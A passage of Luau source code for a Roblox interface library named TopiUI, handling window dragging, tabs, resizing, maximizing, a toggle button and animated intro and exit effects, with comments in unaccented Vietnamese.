	Connect(searchTB:GetPropertyChangedSignal("Text"), function() ApplySearch(searchTB.Text) end)

	-- Drag logic
	local dragging, dragStart, startPos
	local grabbing = false -- dang giu chuot (ke ca luc animation thu nho con chay)

	local function OverControls(pos)
		for _, f in ipairs({ controls, searchBox }) do
			if f.Visible then
				local a, sz = f.AbsolutePosition, f.AbsoluteSize
				if pos.X >= a.X and pos.X <= a.X + sz.X and pos.Y >= a.Y and pos.Y <= a.Y + sz.Y then
					return true
				end
			end
		end
		return false
	end

	Connect(TitleBar.InputBegan, function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			Window._pointer = i.Position
			if Window.Max then
				if OverControls(i.Position) then return end
				-- dang full size: thu nho ve kich thuoc cu NGAY TRONG KHI bam vao con tro, roi tiep tuc keo
				grabbing = true
				Window:RestoreForDrag(i.Position, function()
					if grabbing and Window._pointer then
						dragging = true
						dragStart = Window._pointer
						startPos = Main.Position
					end
				end)
			else
				dragging, dragStart, startPos = true, i.Position, Main.Position
			end
		end
	end)
	Connect(UIS.InputChanged, function(i)
		if i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch then
			Window._pointer = i.Position
			if dragging then
				local d = i.Position - dragStart
				Main.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
			end
		end
	end)
	Connect(UIS.InputEnded, function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			dragging = false
			grabbing = false
		end
	end)

	----------------------------------------------------------------
	-- Sidebar: tabs
	----------------------------------------------------------------
	local TabArea = Create("Frame", {
		Parent = Main, Position = UDim2.fromOffset(12, TITLE_H + 12), Size = UDim2.new(0, tabWidth, 1, -(TITLE_H + 24)),
		BackgroundTransparency = 1, ClipsDescendants = true,
	})
	local TabScroll = Create("ScrollingFrame", {
		Parent = TabArea, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, BorderSizePixel = 0,
		ScrollBarThickness = 0, CanvasSize = UDim2.new(), AutomaticCanvasSize = Enum.AutomaticSize.Y,
	}, {
		Create("UIListLayout", { Padding = UDim.new(0, 4), SortOrder = Enum.SortOrder.LayoutOrder }),
		Create("UIPadding", {
			PaddingLeft = UDim.new(0, 6), PaddingRight = UDim.new(0, 2),
			PaddingTop = UDim.new(0, 2), PaddingBottom = UDim.new(0, 2),
		}),
	})
	local Selector = Create("Frame", {
		Parent = TabArea, Position = UDim2.fromOffset(6, 11), Size = UDim2.new(1, -8, 0, 34),
		BackgroundColor3 = Color3.fromRGB(210, 225, 245), BackgroundTransparency = 0.84, BorderSizePixel = 0, ZIndex = 1,
	}, { Corner(9), Stroke(Color3.fromRGB(225, 240, 255), 1, 0.62) })
	Create("UIGradient", { Parent = Selector, Rotation = 0, Color = ColorSequence.new(Color3.fromRGB(235, 245, 255), Color3.fromRGB(125, 165, 205)), Transparency = NumberSequence.new(0.58) })

	-- Selector nam ngoai TabScroll nen lay vi tri THAT cua nut tab (AbsolutePosition),
	-- chia cho UIScale. Dung duoc khi cuon, doi scale, tab cao khac nhau, keo cua so.
	local selTween
	local function SelectorY(i)
		local t = Window.Tabs[i]
		if not t or not t.Button or not t.Button.Parent then return 11 end
		local sc = uiScale.Scale
		if sc <= 0 then sc = 1 end
		local top = (t.Button.AbsolutePosition.Y - TabArea.AbsolutePosition.Y) / sc
		return top
	end
	-- Moi frame: neu khong dang tween thi bam sat tab da chon (bat ca cuon touch/quan tinh,
	-- layout doi, tab moi them). Dang tween thi de tween chay.
	local lastSelY
	Connect(RunService.RenderStepped, function()
		if not Window.Selected then return end
		if selTween and selTween.PlaybackState == Enum.PlaybackState.Playing then
			lastSelY = nil
			return
		end
		local y = SelectorY(Window.Selected)
		if y ~= lastSelY then
			lastSelY = y
			Selector.Position = UDim2.fromOffset(6, y)
		end
	end)

	local TabDisplay = NewLabel(Main, "", 28, Enum.FontWeight.SemiBold, Theme.Text, 0, {
		Position = UDim2.fromOffset(tabWidth + 28, TITLE_H + 12), Size = UDim2.new(1, -(tabWidth + 40), 0, 34),
		AutomaticSize = Enum.AutomaticSize.None, TextWrapped = false,
	})
	local ContainerHolder = Create("Frame", {
		Parent = Main, Position = UDim2.fromOffset(tabWidth + 26, TITLE_H + 56), Size = UDim2.new(1, -(tabWidth + 38), 1, -(TITLE_H + 68)),
		BackgroundTransparency = 1, ClipsDescendants = true,
	})

	TabDisplayRef = TabDisplay
	ResultsPage = Create("ScrollingFrame", {
		Name = "SearchResults", Parent = ContainerHolder, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, BorderSizePixel = 0,
		ScrollBarThickness = 3, ScrollBarImageColor3 = Color3.new(1, 1, 1), ScrollBarImageTransparency = 0.95,
		CanvasSize = UDim2.new(), AutomaticCanvasSize = Enum.AutomaticSize.Y, Visible = false,
	}, {
		Create("UIListLayout", { Padding = UDim.new(0, 8), SortOrder = Enum.SortOrder.LayoutOrder }),
		Create("UIPadding", {
			PaddingLeft = UDim.new(0, 2), PaddingTop = UDim.new(0, 2),
			PaddingRight = UDim.new(0, 8), PaddingBottom = UDim.new(0, 4),
		}),
	})
	EmptyLbl = NewLabel(ResultsPage, "No results", 13, Enum.FontWeight.Regular, Theme.SubText, 0, {
		LayoutOrder = 2000000000, Visible = false,
	})

	function Window:SelectTab(i)
		local target = self.Tabs[i]
		if not target then return end
		self.Selected = i
		for idx, t in pairs(self.Tabs) do
			local sel = idx == i
			Tween(t.Button, 0.15, { BackgroundTransparency = sel and 0.89 or 1 })
			Tween(t.Label, 0.15, { TextTransparency = sel and 0 or 0.4 })
			Tween(t.Stroke, 0.15, { Transparency = sel and 0.5 or 1 })
			if t.Icon then Tween(t.Icon, 0.15, { ImageTransparency = sel and 0 or 0.4 }) end
			t.Page.Visible = sel and not self._searching
		end
		if selTween then selTween:Cancel() end
		-- layout chua tinh xong (tab vua them) thi bo tween, vong lap RenderStepped se tu snap vao dung cho
		if target.Button.AbsoluteSize.Y > 0 then
			if Library.PerformanceMode then
				Selector.Position = UDim2.fromOffset(6, SelectorY(i))
			else
				selTween = TweenS(Selector, 0.48, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, { Position = UDim2.fromOffset(6, SelectorY(i)) })
			end
		else
			selTween = nil
		end
		if not self._searching then TabDisplay.Text = target.Title end
		TabDisplay.TextTransparency = 1
		Tween(TabDisplay, 0.3, { TextTransparency = 0 })
		target.Page.Position = UDim2.fromOffset(0, 14)
		Tween(target.Page, 0.25, { Position = UDim2.fromOffset(0, 0) })
	end

	function Window:AddTab(tcfg)
		tcfg = tcfg or {}
		self.TabCount += 1
		local index = self.TabCount
		local tab = { Title = tcfg.Title or "Tab", Index = index }
		tab.Button = Create("TextButton", {
			Parent = TabScroll, Size = UDim2.new(1, 0, 0, 34), BackgroundColor3 = Color3.new(1, 1, 1),
			BackgroundTransparency = 1, Text = "", AutoButtonColor = false, LayoutOrder = index, BorderSizePixel = 0, ZIndex = 2,
		}, { Corner(6) })
		tab.Stroke = Stroke(Theme.ElementBorder, 1, 1)
		tab.Stroke.Parent = tab.Button
		local offset = 14
		local icon = tcfg.Icon
		if icon and icon ~= "" then
			if tonumber(icon) then icon = "rbxassetid://" .. icon end
			tab.Icon = Create("ImageLabel", {
				Parent = tab.Button, BackgroundTransparency = 1, AnchorPoint = Vector2.new(0, 0.5),
				Position = UDim2.new(0, 12, 0.5, 0), Size = UDim2.fromOffset(16, 16), Image = icon,
				ImageColor3 = Theme.Accent, ImageTransparency = 0.4,
			})
			offset = 38
		end
		tab.Label = NewLabel(tab.Button, tab.Title, 12, Enum.FontWeight.Medium, Theme.Text, 0.4, {
			Position = UDim2.fromOffset(offset, 0), Size = UDim2.new(1, -(offset + 6), 1, 0),
			AutomaticSize = Enum.AutomaticSize.None, TextWrapped = false,
		})
		Connect(tab.Button.MouseEnter, function()
			if Window.Selected ~= index then Tween(tab.Button, 0.1, { BackgroundTransparency = 0.95 }) end
		end)
		Connect(tab.Button.MouseLeave, function()
			if Window.Selected ~= index then Tween(tab.Button, 0.1, { BackgroundTransparency = 1 }) end
		end)
		Connect(tab.Button.MouseButton1Click, function()
			-- dang tim kiem thi bam tab = thoat ket qua, mo tab do
			if Window._searching then searchTB.Text = "" end
			Window:SelectTab(index)
		end)

		tab.Page = Create("ScrollingFrame", {
			Parent = ContainerHolder, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, BorderSizePixel = 0,
			ScrollBarThickness = 3, ScrollBarImageColor3 = Color3.new(1, 1, 1), ScrollBarImageTransparency = 0.95,
			CanvasSize = UDim2.new(), AutomaticCanvasSize = Enum.AutomaticSize.Y, Visible = false,
		}, {
			Create("UIListLayout", { Padding = UDim.new(0, 8), SortOrder = Enum.SortOrder.LayoutOrder }),
			Create("UIPadding", {
				PaddingLeft = UDim.new(0, 2), PaddingTop = UDim.new(0, 2),
				PaddingRight = UDim.new(0, 8), PaddingBottom = UDim.new(0, 4),
			}),
		})
		tab.Page:SetAttribute("TabTitle", tab.Title)
		tab.Page:SetAttribute("TabIndex", index)
		tab.Container = tab.Page
		self.Tabs[index] = tab
		if index == 1 then self:SelectTab(1) end
		return setmetatable(tab, { __index = Elements })
	end

	-- Doi scale ca UI (1 = 580x460 goc). Giu nguyen tam UI.
	function Window:SetScale(n)
		n = math.clamp(tonumber(n) or 1, 0.3, 3)
		uiScale.Scale = n
		Library._uiScale = n
	end

	-- Dat lai kich thuoc HIEN THI, thu nho/phong to ca UI theo ti le (giong cfg.Size luc tao)
	function Window:SetSize(udim)
		local ga = gui.AbsoluteSize
		local w = udim.X.Scale * ga.X + udim.X.Offset
		local h = udim.Y.Scale * ga.Y + udim.Y.Offset
		local sc = math.clamp(math.min(w / BASE_W, h / BASE_H), 0.3, 3)
		uiScale.Scale = sc
		Library._uiScale = sc
		local logical = UDim2.fromOffset(w / sc, h / sc)
		Main.Size = logical
		if not self.Max then self._savedSize = logical end
	end

	function Window:SetTransparency(n)
		Window._transparency = n
		Bg.BackgroundTransparency = (Library.GraphicsLevel or 10) > 1 and math.max(n, 0.72) or n
	end

	local Lighting = game:GetService("Lighting")
	local glassBlur
	pcall(function()
		glassBlur = Lighting:FindFirstChild("TopiLiquidGlassBlur")
		if not glassBlur then
			glassBlur = Instance.new("BlurEffect")
			glassBlur.Name = "TopiLiquidGlassBlur"
			glassBlur.Size = 8
			glassBlur.Enabled = false
			glassBlur.Parent = Lighting
		end
	end)
	local function ApplyGraphicsMode()
		local level = ReadGraphicsLevel()
		Library.GraphicsLevel = level
		Library.PerformanceMode = level <= 1
		local glassEnabled = level > 1
		GlassLayer.Visible = glassEnabled
		Bg.BackgroundTransparency = glassEnabled and math.max(transparency, 0.72) or transparency
		if glassBlur then
			glassBlur.Size = math.clamp(4 + level * 0.65, 5, 10)
			glassBlur.Enabled = glassEnabled and Main.Visible
		end
	end
	Library._ApplyGraphicsMode = ApplyGraphicsMode
	Window._glassBlur = glassBlur
	ApplyGraphicsMode()
	local lastQualityCheck = 0
	Connect(RunService.Heartbeat, function()
		if Library.Unloaded or os.clock() - lastQualityCheck < 1 then return end
		lastQualityCheck = os.clock()
		local level = ReadGraphicsLevel()
		if level ~= Library.GraphicsLevel then ApplyGraphicsMode() end
		if glassBlur then glassBlur.Enabled = level > 1 and Main.Visible end
	end)

	Window.MinimizeKey = minimizeKey

	local function KeyName(k)
		return typeof(k) == "EnumItem" and k.Name or tostring(k)
	end

	----------------------------------------------------------------
	-- Nut toggle an/hien UI
	----------------------------------------------------------------
	local TOGGLE_IMAGE = cfg.ToggleImage or "rbxassetid://77671524243147"
	local TOGGLE_SIZE = cfg.ToggleSize or 50
	local SHOWN_RATIO = 0.95
	local HIDDEN_RATIO = 0.75

	local toggle = Create("TextButton", {
		Name = "TopiToggle", Parent = gui,
		Position = cfg.TTogglePosition or UDim2.fromOffset(20, 250),
		Size = UDim2.fromOffset(TOGGLE_SIZE, TOGGLE_SIZE),
		BackgroundColor3 = Color3.fromRGB(45, 45, 45), BackgroundTransparency = 0.2,
		Text = "", AutoButtonColor = false, BorderSizePixel = 0, ZIndex = 100,
	}, {
		Create("UICorner", { CornerRadius = UDim.new(1, 0) }),
		Stroke(Theme.AcrylicBorder, 1, 0.3),
	})
	local toggleScale = Create("UIScale", { Parent = toggle, Scale = 1 })
	local logo = Create("ImageLabel", {
		Parent = toggle, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.fromOffset(TOGGLE_SIZE * SHOWN_RATIO, TOGGLE_SIZE * SHOWN_RATIO),
		BackgroundTransparency = 1, Image = TOGGLE_IMAGE, ZIndex = 101,
	}, { Create("UICorner", { CornerRadius = UDim.new(1, 0) }) })

	local function UpdateToggle(visible)
		local ratio = visible and SHOWN_RATIO or HIDDEN_RATIO
		Tween(logo, 0.2, { Size = UDim2.fromOffset(TOGGLE_SIZE * ratio, TOGGLE_SIZE * ratio) })
		Tween(toggle, 0.2, {
			BackgroundColor3 = visible and Color3.fromRGB(45, 45, 45) or Color3.new(1, 1, 1),
			BackgroundTransparency = visible and 0.2 or 0,
		})
	end
	UpdateToggle(true)

	-- hover / nhan: nut nay nhu giot nuoc
	Connect(toggle.MouseEnter, function()
		TweenS(toggleScale, 0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1.07 })
	end)
	Connect(toggle.MouseLeave, function()
		TweenS(toggleScale, 0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
	end)

	local flow = FlowAnim.new(Window, toggle, toggleScale)
	Window._flow = flow

	function Window:SetVisible(v)
		-- chi chan luc intro / dang thoat; Hide/Show dang chay thi van cho nhan de len
		if flow.Locked or Library._exiting then return end
		self.Minimized = not v
		if v then
			UpdateToggle(true)
			flow:Show()
		else
			UpdateToggle(false)
			flow:Hide()
		end
		if Window._glassBlur then Window._glassBlur.Enabled = (Library.GraphicsLevel or 10) > 1 and v end
		if v == false and self._hinted ~= true then
			self._hinted = true
			Library:Notify({
				Title = "TopiUI",
				Content = "Nhấn " .. KeyName(self.MinimizeKey) .. " hoặc bấm logo để ẩn/hiện UI.",
				Duration = 5,
			})
		end
	end

	function Window:Minimize()
		self:SetVisible(self.Minimized)
	end

	-- HIEU UNG THOAT: UI thu nho ve tam, toggle bi keo ve tam, roi "pum" no tung ra tu tam, mo dan, xoa UI
	function Window:PlayExit(onDone)
		if Library.PerformanceMode then
			if onDone then onDone() end
			return
		end
		local finished = false
		local function Done()
			if finished then return end
			finished = true
			if onDone then onDone() end
		end
		-- failsafe: du co loi gi trong animation thi van xoa UI
		task.delay(2.5, Done)

		local ok = pcall(function()
			local function Ctr(inst)
				local a, s = inst.AbsolutePosition, inst.AbsoluteSize
				local g = gui.AbsolutePosition
				return Vector2.new(a.X + s.X / 2 - g.X, a.Y + s.Y / 2 - g.Y)
			end

			-- khoa thao tac + dung cac animation dang chay
			if self._maxTween then self._maxTween:Cancel() end
			if self._flow then self._flow:_Cancel() end
			if self._shrinkConn then
				self._shrinkConn:Disconnect()
				self._shrinkConn = nil
			end
			pcall(function() toggle.Interactable = false end)
			pcall(function() Main.Interactable = false end)

			local winShown = Main.Visible and Main.GroupTransparency < 0.9
			local tcenter = Ctr(toggle)
			local center = winShown and Ctr(Main) or tcenter

			-- doi AnchorPoint cua toggle ve tam de keo ve tam UI ma khong bi nhay vi tri
			toggle.AnchorPoint = Vector2.new(0.5, 0.5)
			toggle.Position = UDim2.fromOffset(tcenter.X, tcenter.Y)

			-- PHA 1: UI thu nho theo tam, toggle bay ve tam
			local T1 = 0.55
			if winShown then
				local info = TweenInfo.new(T1, Enum.EasingStyle.Back, Enum.EasingDirection.In)
				local sc = uiScale.Scale
				TweenService:Create(Main, info, { Size = UDim2.fromOffset(56 / sc, 56 / sc) }):Play()
				TweenService:Create(self._corner, info, { CornerRadius = UDim.new(0, 28 / sc) }):Play()
			end
			TweenS(toggle, T1, Enum.EasingStyle.Quart, Enum.EasingDirection.InOut, {
				Position = UDim2.fromOffset(center.X, center.Y),
			})
			TweenS(toggleScale, T1, Enum.EasingStyle.Quad, Enum.EasingDirection.In, { Scale = 0.8 })

			-- PHA 2: PUM
			task.delay(T1 + 0.02, function()
				if not Main.Parent then return Done() end

				-- UI + toggle mo dan
				TweenService:Create(Main, TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
					GroupTransparency = 1,
				}):Play()
				TweenS(toggleScale, 0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Scale = 1.6 })
				task.delay(0.1, function()
					if not toggle.Parent then return end
					Tween(toggle, 0.3, { BackgroundTransparency = 1 })
					Tween(logo, 0.3, { ImageTransparency = 1 })
					for _, d in ipairs(toggle:GetDescendants()) do
						if d:IsA("UIStroke") then Tween(d, 0.3, { Transparency = 1 }) end
					end
				end)

				local function At(props)
					props.Parent = gui
					props.AnchorPoint = Vector2.new(0.5, 0.5)
					props.Position = UDim2.fromOffset(center.X, center.Y)
					props.BorderSizePixel = 0
					return props
				end

				-- tia sang
				local flash = Create("Frame", At({
					Size = UDim2.fromOffset(24, 24), BackgroundColor3 = Color3.new(1, 1, 1),
					BackgroundTransparency = 0.05, ZIndex = 199,
				}), { Round() })
				TweenS(flash, 0.4, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
					Size = UDim2.fromOffset(200, 200), BackgroundTransparency = 1,
				})
				task.delay(0.45, function() SafeDestroy(flash) end)

				-- song xung kich
				for _, rc in ipairs({ { 440, 0.7, 0 }, { 300, 0.55, 0.08 } }) do
					task.delay(rc[3], function()
						if not gui.Parent then return end
						local ring = Create("Frame", At({
							Size = UDim2.fromOffset(30, 30), BackgroundTransparency = 1, ZIndex = 198,
						}), { Round(), Stroke(Theme.Accent, 3, 0.05) })
						TweenS(ring, rc[2], Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
							Size = UDim2.fromOffset(rc[1], rc[1]),
						})
						TweenS(ring:FindFirstChildOfClass("UIStroke"), rc[2], Enum.EasingStyle.Quad, Enum.EasingDirection.Out, {
							Transparency = 1,
						})
						task.delay(rc[2] + 0.05, function() SafeDestroy(ring) end)
					end)
				end

				-- hat tron bay ra tu tam
				local N = 28
				for i = 1, N do
					local ang = (i / N) * math.pi * 2 + (math.random() - 0.5) * 0.5
					local dist = math.random(90, 280)
					local sz = math.random(4, 10)
					local t = 0.5 + math.random() * 0.35
					local p = Create("Frame", At({
						Size = UDim2.fromOffset(sz, sz), ZIndex = 200,
						BackgroundColor3 = (i % 3 == 0) and Color3.new(1, 1, 1) or Theme.Accent,
					}), { Round() })
					TweenS(p, t, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
						Position = UDim2.fromOffset(center.X + math.cos(ang) * dist, center.Y + math.sin(ang) * dist),
					})
					task.delay(t * 0.35, function()
						if p.Parent then
							TweenS(p, t * 0.65, Enum.EasingStyle.Quad, Enum.EasingDirection.In, {
								BackgroundTransparency = 1, Size = UDim2.fromOffset(0, 0),
							})
						end
					end)
					task.delay(t + 0.1, function() SafeDestroy(p) end)
				end

				-- manh vach bay ra theo huong no
				for i = 1, 12 do
					local ang = (i / 12) * math.pi * 2 + (math.random() - 0.5) * 0.4
					local dist = math.random(140, 320)
					local t = 0.45 + math.random() * 0.25
					local sh = Create("Frame", At({
						Size = UDim2.fromOffset(18, 2), Rotation = math.deg(ang), ZIndex = 200,
						BackgroundColor3 = Theme.Accent,
					}), { Round() })
					TweenS(sh, t, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
						Position = UDim2.fromOffset(center.X + math.cos(ang) * dist, center.Y + math.sin(ang) * dist),
					})
					task.delay(t * 0.3, function()
						if sh.Parent then
							TweenS(sh, t * 0.7, Enum.EasingStyle.Quad, Enum.EasingDirection.In, {
								BackgroundTransparency = 1, Size = UDim2.fromOffset(4, 2),
							})
						end
					end)
					task.delay(t + 0.1, function() SafeDestroy(sh) end)
				end

				-- cho hieu ung tan het roi moi xoa UI
				task.delay(0.9, Done)
			end)
		end)
		if not ok then Done() end
	end

	-- MAXIMIZE / RESTORE
	local maxIconInner = maxIcon
	function Window:ToggleMaximize()
		if self.Max then
			self.Max = false
			local info = TweenInfo.new(0.25, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)
			if self._maxTween then self._maxTween:Cancel() end
			self._maxTween = TweenS(Main, 0.25, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
				Size = self._savedSize,
				Position = self._savedPos,
			})
			for _, c in ipairs(maxIconInner:GetChildren()) do SafeDestroy(c) end
			DrawMaximize(maxIconInner, 10, Theme.Text)
		else
			self.Max = true
			self._savedSize = Main.Size
			self._savedPos = Main.Position
			local info = TweenInfo.new(0.25, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)
			if self._maxTween then self._maxTween:Cancel() end
			self._maxTween = TweenS(Main, 0.25, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
				Size = UDim2.new(1 / uiScale.Scale, -16 / uiScale.Scale, 1 / uiScale.Scale, -16 / uiScale.Scale),
				Position = UDim2.fromScale(0.5, 0.5),
			})
			for _, c in ipairs(maxIconInner:GetChildren()) do SafeDestroy(c) end
			DrawRestore(maxIconInner, 8, Theme.Text)
		end
	end

	-- Keo title bar luc dang full size: vua thu nho ve size cu, vua bam theo con tro
	function Window:RestoreForDrag(pointer, onDone)
		if not self.Max then return end
		self.Max = false
		if self._maxTween then self._maxTween:Cancel() end
		for _, c in ipairs(maxIconInner:GetChildren()) do SafeDestroy(c) end
		DrawMaximize(maxIconInner, 10, Theme.Text)

		local ga, gp = gui.AbsoluteSize, gui.AbsolutePosition
		local fromSize, fromPos = Main.AbsoluteSize, Main.AbsolutePosition
		local ss = self._savedSize
		local sc = uiScale.Scale
		local toW = (ss.X.Scale * ga.X + ss.X.Offset) * sc
		local toH = (ss.Y.Scale * ga.Y + ss.Y.Offset) * sc
		-- giu nguyen vi tri con tro tren title bar theo ti le ngang
		local rx = fromSize.X > 0 and math.clamp((pointer.X - fromPos.X) / fromSize.X, 0, 1) or 0.5
		local yoff = math.clamp(pointer.Y - fromPos.Y, 0, TITLE_H)

		if self._shrinkConn then self._shrinkConn:Disconnect() end
		local t0, DUR = os.clock(), 0.2
		local conn
		conn = RunService.Heartbeat:Connect(function()
			if Library.Unloaded or not Main.Parent then
				conn:Disconnect()
				self._shrinkConn = nil
				return
			end
			local a = math.clamp((os.clock() - t0) / DUR, 0, 1)
			local e = 1 - (1 - a) ^ 3
			local w = fromSize.X + (toW - fromSize.X) * e
			local h = fromSize.Y + (toH - fromSize.Y) * e
			local pt = self._pointer or pointer
			Main.Size = UDim2.fromOffset(w / sc, h / sc)
			Main.Position = UDim2.fromOffset(pt.X - rx * w + w / 2 - gp.X, pt.Y - yoff + h / 2 - gp.Y)
			if a >= 1 then
				conn:Disconnect()
				self._shrinkConn = nil
				Main.Size = ss
				if onDone then onDone() end
			end
		end)
		self._shrinkConn = conn
	end

	Connect(maxBtn.MouseButton1Click, function() Window:ToggleMaximize() end)
	Connect(minBtn.MouseButton1Click, function() Window:Minimize() end)
	Connect(closeBtn.MouseButton1Click, function() Library:Unload() end)

	Connect(UIS.InputBegan, function(input)
		if input.UserInputType ~= Enum.UserInputType.Keyboard then return end
		if UIS:GetFocusedTextBox() then return end
		if (Library.BindCount or 0) > 0 then return end
		local key = Window.MinimizeKey
		if input.KeyCode == key or input.KeyCode.Name == key then
			Window:Minimize()
		end
	end)

	do
		local pressing, dragged, startPos2, startInput = false, false, nil, nil
		Connect(toggle.InputBegan, function(i)
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				pressing, dragged, startPos2, startInput = true, false, toggle.Position, i.Position
				TweenS(toggleScale, 0.15, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Scale = 0.9 })
			end
		end)
		Connect(UIS.InputChanged, function(i)
			if not pressing then return end
			if i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch then
				local d = i.Position - startInput
				if dragged or d.Magnitude > 6 then
					dragged = true
					toggle.Position = UDim2.new(startPos2.X.Scale, startPos2.X.Offset + d.X, startPos2.Y.Scale, startPos2.Y.Offset + d.Y)
				end
			end
		end)
		Connect(UIS.InputEnded, function(i)
			if not pressing then return end
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				pressing = false
				TweenS(toggleScale, 0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
				if not dragged then Window:Minimize() end
			end
		end)
	end

	----------------------------------------------------------------
	-- RESIZE GRIP (goc duoi phai)
	----------------------------------------------------------------
	local grip = Create("Frame", {
		Name = "ResizeGrip",
		Parent = Main,
		AnchorPoint = Vector2.new(1, 1),
		Position = UDim2.new(1, -2, 1, -2),
		Size = UDim2.fromOffset(18, 18),
		BackgroundTransparency = 1,
		ZIndex = 200,
	})
	for i = 1, 3 do
		Create("Frame", {
			Parent = grip,
			AnchorPoint = Vector2.new(1, 1),
			Position = UDim2.new(1, -2 - i * 3, 1, -2),
			Size = UDim2.fromOffset(2, i * 3 + 2),
			BackgroundColor3 = Theme.Text,
			BackgroundTransparency = 0.5,
			BorderSizePixel = 0,
			Rotation = -45,
		})
	end

	local resizing = false
	local resizeStart, startSize, startPos3

	Connect(grip.InputBegan, function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			if Window.Max then return end
			resizing = true
			resizeStart = i.Position
			startSize = Main.AbsoluteSize
			startPos3 = Main.AbsolutePosition
		end
	end)

	Connect(UIS.InputChanged, function(i)
		if not resizing then return end
		if i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch then
			local d = i.Position - resizeStart
			local sc = uiScale.Scale
			local newX = math.max(startSize.X + d.X, 420 * sc)
			local newY = math.max(startSize.Y + d.Y, 260 * sc)

			Main.Size = UDim2.fromOffset(newX / sc, newY / sc)

			local guiAbs = gui.AbsolutePosition
			local newCenterX = startPos3.X + newX / 2
			local newCenterY = startPos3.Y + newY / 2

			Main.Position = UDim2.new(
				0, newCenterX - guiAbs.X,
				0, newCenterY - guiAbs.Y
			)
		end
	end)

	Connect(UIS.InputEnded, function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			if resizing then
				resizing = false
				if not Window.Max then
					Window._savedSize = Main.Size
					Window._savedPos = Main.Position
				end
			end
		end
	end)

	Window._savedSize = Main.Size
	Window._savedPos = Main.Position

	----------------------------------------------------------------
	-- INTRO: UI tu an luc bat, toggle hien ra o tam UI roi bay ve pos cua no
	-- cfg.AutoHide = false de tat (UI hien san nhu cu)
	----------------------------------------------------------------
	local autoHide = cfg.AutoHide ~= false
	if autoHide then
		Window.Minimized = true
		Main.Visible = false
		toggle.Visible = false
		flow.Locked = true -- khoa Minimize/SetVisible trong luc intro chay
	end

	function Window:PlayIntro()
		if not autoHide or self._introPlayed then return end
		self._introPlayed = true
		if Library.PerformanceMode then
			Main.Visible = false
			toggle.Visible = true
			flow.Locked = false
			return
		end

		task.spawn(function()
			local function Dead()
				return Library.Unloaded or Library._exiting or not toggle.Parent
			end

			RunService.Heartbeat:Wait() -- doi layout tinh xong
			if Dead() then flow.Locked = false return end

			local ga = gui.AbsoluteSize
			-- tam UI (Main co AnchorPoint 0.5, 0.5)
			local mp = Main.Position
			local center = Vector2.new(mp.X.Scale * ga.X + mp.X.Offset, mp.Y.Scale * ga.Y + mp.Y.Offset)
			-- tam toggle o vi tri that cua no
			local homePos, homeAnchor = toggle.Position, toggle.AnchorPoint
			local home = Vector2.new(
				homePos.X.Scale * ga.X + homePos.X.Offset + TOGGLE_SIZE * (0.5 - homeAnchor.X),
				homePos.Y.Scale * ga.Y + homePos.Y.Offset + TOGGLE_SIZE * (0.5 - homeAnchor.Y)
			)

			pcall(function() toggle.Interactable = false end)
			toggle.AnchorPoint = Vector2.new(0.5, 0.5)
			toggle.Position = UDim2.fromOffset(center.X, center.Y)
			toggleScale.Scale = 0
			UpdateToggle(false)
			toggle.Visible = true

			-- PHA 1: toggle "pop" ra o tam UI + vong song
			TweenS(toggleScale, 0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1.2 })
			local ring = Create("Frame", {
				Parent = gui, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromOffset(center.X, center.Y),
				Size = UDim2.fromOffset(TOGGLE_SIZE, TOGGLE_SIZE), BackgroundTransparency = 1, BorderSizePixel = 0, ZIndex = 99,
			}, { Round(), Stroke(Theme.Accent, 2, 0.1) })
			TweenS(ring, 0.55, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
				Size = UDim2.fromOffset(TOGGLE_SIZE * 2.4, TOGGLE_SIZE * 2.4),
			})
			TweenS(ring:FindFirstChildOfClass("UIStroke"), 0.55, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 1 })
			task.delay(0.6, function() SafeDestroy(ring) end)

			task.wait(0.4)
			if Dead() then SafeDestroy(ring) flow.Locked = false return end
			TweenS(toggleScale, 0.15, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Scale = 1 })
			task.wait(0.15)
			if Dead() then flow.Locked = false return end

			-- PHA 2: bay tu tam UI ra pos cua toggle (kem giot nuoc theo sau)
			local T = 0.65
			for i = 1, 3 do
				Droplet(center, home, (i - 1) * 0.05, 0.45, math.random(10, 16), nil, true)
			end
